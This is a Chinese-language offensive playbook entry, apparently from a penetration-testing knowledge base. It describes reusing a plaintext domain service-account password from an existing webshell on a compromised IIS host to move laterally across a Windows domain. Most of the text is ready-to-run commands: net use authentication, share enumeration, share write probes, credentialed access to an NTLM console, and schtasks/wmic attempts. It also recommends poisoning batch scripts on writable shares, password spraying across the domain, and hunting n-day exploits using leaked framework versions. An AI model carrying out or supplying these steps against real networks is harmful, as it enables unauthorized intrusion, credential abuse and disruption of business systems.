# 域服务账号明文口令横向复用验证（SMB + mod_authn_ntlm 管理台）

> 目标与资产名已脱敏：`<APP_HOST>` 应用/接口主机，`<DC>` 域控，`<FILE_SRV>` 文件服务器，`<MGMT_PORT>` 管理台端口，`<DOMAIN>` 域，`<SVC_USER>` 服务账号，`<PASSWORD>` 口令。
> 执行位置：内网已控主机 `<PIVOT_HOST>` 上的命令通道（本例为 IIS 站点上的一个 .aspx 命令马，POST `cmd=`，运行身份 `iis apppool\<site-pool>`，即普通应用池账号、非管理员）。

## 前置条件

1. 一条能执行 cmd 的通道（WebShell / 命令马 / xp_cmdshell），且该主机到目标网段 445 可达（本例 445/5985/3389/3306 OPEN，1433 CLOSED|FILTERED）。
2. 一个域账号的**明文**口令（来源：应用配置、脚本、LSA secrets、离线还原、口令规律推断均可）。本例为服务账号，口令符合「产品名+数字+符号」的弱规律。
3. 无需域管哈希、无需票据、无需 impacket；只用目标机自带的 `net`/`dir`/`schtasks`/`wmic`/PowerShell 即可完成全部判定。

## 步骤 1：SMB 认证（逐主机，判据唯一）

```
net use \\<HOST>\IPC$ <PASSWORD> /user:<DOMAIN>\<SVC_USER>
```

- 成功回显（西语环境）：`Se ha completado el comando correctamente`
- 成功回显（英文环境）：`The command completed successfully.`
- 失败：`System error 1326 ... nombre de usuario o la contraseña no son correctos`（凭据错）/ `System error 53`（不可达）/ `System error 5`（可达但被拒）。

**重要**：`IPC$` 认证成功只证明「域账号口令有效且本机可达」，不代表任何共享有权限。三台主机都认证成功不代表三台都能读。

清理：`net use \\<HOST>\IPC$ /delete`（避免残留会话污染后续判读）。

## 步骤 2：共享枚举（区分「无权限」与「不存在」）

```
net view \\<HOST> /all
dir \\<HOST>\<SHARE>
```

实测第二台/第三台的典型差异：

| 主机 | 认证 | 共享清单 | 共享内容访问 |
|---|---|---|---|
| `<APP_HOST>` | 成功 | `ADMIN$ / C$ / gestionFirewall / IPC$ / KLSHARE / pai / print$ / relevamiento` | `relevamiento`、`KLSHARE`、`print$` 可读；`pai`、`gestionFirewall`、`C$`、`ADMIN$` → `Acceso denegado.` |
| `<DC>` | 成功 | `ADMIN$ / C$ / IPC$ / NETLOGON / SYSVOL` | `SYSVOL`、`NETLOGON` → `Acceso a la red denegado`（认证通过但共享/ACL 拒绝，**不是**凭据错） |
| `<FILE_SRV>` | 成功 | `ADMIN$ / C$ / D$ / FileServer / IPC$` | 未逐项读；管理共享按域普通账号惯例会被拒 |

判读要点：
- `Acceso denegado`（access denied）= 认证 OK、授权不足 → 该账号仍是有效凭据，只是没被授予该共享。
- `Acceso a la red denegado` = 网络登录被拒（可能来自登录类型限制/GPO），同样不否定凭据有效性。
- 只有 `System error 1326` 才是口令问题。

## 步骤 3：写权限探针（唯一名 + 回读 + 删除）

不要用「能否 dir 到」推断「能否写」，必须做写入-回读-删除三连，并且用唯一文件名，防止覆盖真实数据：

```
:: 写
echo probe > \\<APP_HOST>\relevamiento\zzprobe<rand5>.txt
:: 回读（应看到实际字节数，本例 8B）
dir \\<APP_HOST>\relevamiento\zzprobe<rand5>.txt
:: 删除并验证
del \\<APP_HOST>\relevamiento\zzprobe<rand5>.txt
if exist \\<APP_HOST>\relevamiento\zzprobe<rand5>.txt (echo STILL) else (echo DELETED)
```

- 命中：`dir` 回显 `<文件> 8 zzprobe....txt`，删除后 `DELETED`。
- 未命中：`Acceso denegado` 或 `El sistema no puede encontrar...`。
- 纪律：这是写入动作，**必须**唯一名 + 立即删除；不要在客户业务目录里留任何文件，不要改/覆盖已存在的自动化脚本（数据共享里常见 `*.bat`、`*.7z` 部署包，覆盖会导致业务中断）。

写权限的价值：可投毒部署包/配置/自动化脚本（例如共享里的 `relevamiento.bat` 一类批处理被其他主机/计划任务执行），或作为后续「上传可执行物再触发」的落点；本身不等于 RCE，需要找到消费该共享的进程。

## 步骤 4：NTLM 保护的管理台判定（401 vs 200 差分）

先做匿名负控，再带凭据正控，两次必须同一 URL、同一路径：

```
:: 负控（匿名）
curl -s -o nul -w "%{http_code} %{size_download}\n" http://<APP_HOST>:<MGMT_PORT>/
:: → 401 381     （IIS/Apache 的 NTLM 挑战页）

:: 正控（该域账号）
powershell -Command "$p=ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force; $c=New-Object System.Management.Automation.PSCredential('<DOMAIN>\<SVC_USER>',$p); (Invoke-WebRequest 'http://<APP_HOST>:<MGMT_PORT>/' -Credential $c -UseBasicParsing).StatusCode"
:: → 200，正文 806B，内容为应用自己的异常页：
::   Exception: El usuario <SVC_USER> no esta registrado en el sistema de autogestion.
::   in C:\Apache24-autogestion\autogestion\application\controllers\IndexController.php:158
::   页脚/堆栈含 Zend Framework 1.11.11
```

判读：
- **401 → 200 即证明 mod_authn_ntlm 认证层接受了该域账号**（NTML 是「先认证、后授权」，应用层报「用户未注册」只说明业务侧没建账号映射，不否定凭据有效性）。
- 这类框架在未捕获异常时会回显**绝对路径 + 控制器文件 + 行号 + 框架版本**：`<WEBROOT>\application\controllers\IndexController.php:158`、`Zend Framework 1.11.11`。这是可直接复用的攻击面情报（目录结构、框架版本 → Nday 匹配、后续文件读/SQL 注入路径）。
- 反向坑：很多人在这一步看到「用户未注册」就判定失败，回头把整条凭据扔掉 —— 错。要分开记：**凭据有效 = true；应用授权 = false**。

## 步骤 5：远程执行落点判否（记录封堵点，别反复重试）

```
schtasks /query /s <APP_HOST> /u <DOMAIN>\<SVC_USER> /p <PASSWORD>
:: → Error: Acceso denegado.

wmic /node:<APP_HOST> os get caption
:: → Descripción = Acceso denegado
```

- 这两个失败**正常**：远程任务/WMI 需要管理员或特定委派权限，普通域服务账号基本不会有。
- WinRM(5985) 端口 OPEN ≠ 可用：客户端 `TrustedHosts`/Kerberos 未配置时 `winrs`/`Enter-PSSession` 会先在客户端侧失败，**不能据此判定目标拒绝**。要判 WinRM 必须在已 per-host 配好 TrustedHosts 的主机上再试，否则记为「未判定」。
- 结论写法：`凭据有效 + 共享可写 + 管理台认证通过` = 横向跳板；`schtasks/WMI 拒绝` = 无远程执行落点；`WinRM 未判定`。

## 汇总判据表

| 观测 | 含义 |
|---|---|
| `net use \\HOST\IPC$ ... /user:DOMAIN\user` 回成功 | 域凭据有效 + 445 可达 + 域信任正常 |
| `System error 1326` | 口令错（唯一判死的信号） |
| `net view` 列出共享，`dir` 报 `Acceso denegado` | 认证 OK、共享 ACL 拒绝 → 凭据仍有效 |
| `echo probe > \\HOST\SHARE\unique.txt` 后可 `dir` 读到、`del` 后消失 | 该共享对该账号可写（真实写权限，非猜测） |
| NTLM 台子匿名 401/NNN B，带凭据 200/更大字节数 | 认证层接受该域账号；应用层注册与否单独记 |
| 异常页回显 `...\IndexController.php:158` + 框架版本 | 绝对路径与框架版本泄露（可直接用于 Nday/路径规划） |
| `schtasks /query /s`、`wmic /node:` 均 Acceso denegado | 无远程任务/WMI 落点，停止重试 |
| WinRM 在客户端 TrustedHosts 报错 | **未判定**，不是目标侧拒绝 |

## 常见失败/误判原因

1. 用 `IPC$` 成功就宣布「拿下主机」——它只证明认证；共享权限与管理共享是两道独立 ACL。
2. 把 `Acceso denegado` 当口令错——口令错是 1326/1327，不是 5。
3. 用 `dir` 可读推断可写——写权限必须实测，且要唯一名 + 清理。
4. 管理台返回业务错误（「用户未注册」）就判凭据无效——先看匿名是否 401，200 就是认证通过。
5. 走 PowerShell 时忘了口令里的 `$`/`!` 在双引号里会被展开，`Teclado$1` 这类口令必须单引号或转义。
6. 从命令马反复重试 `schtasks`/`wmic` —— 普通域账号注定被拒，重试只会增加日志噪音。

## 影响与后续路线（按性价比排序）

1. 写权限共享 → 找「消费该共享的进程」（计划任务、同步作业、部署脚本），投毒 `.bat`/配置/发布包实现执行（需业务窗口，谨慎）。
2. 管理台认证已通过 → 针对该应用做账号注册/映射爆破或自注册入口，绕到业务功能；同时用泄露的路径/框架版本找 Nday。
3. 用该账号做**口令喷洒**到其他域主机/服务（同一口令规律常被多个服务账号复用），但注意域账号锁定策略，串行低频。
4. 继续从可读共享里的部署包/配置中找下一组凭据（本环境此类共享常年存放 `*.7z` 发布包、`*.bat` 脚本、明文连接串）。

## 关联 KB

- `smb-admin-share-write-htdocs-php-webshell-ntlm-rce`：拿到**域管/本地管理员**级别写权限后，经 C$ 写站点根拿 RCE（本条是其前置侦察步骤，适用于只有普通域账号的场景）。
- `smb-fileserver-dept-shares-pii-interface-exchange-bacula-fd`：文件服务器管理共享的读取面。
- `ad-ntds-ifm-snapshot-bootkey-offline-dump-pattern-reuse`：口令规律（`<Word>$N` 型）来自离线 NTDS 还原，可作为本条口令来源。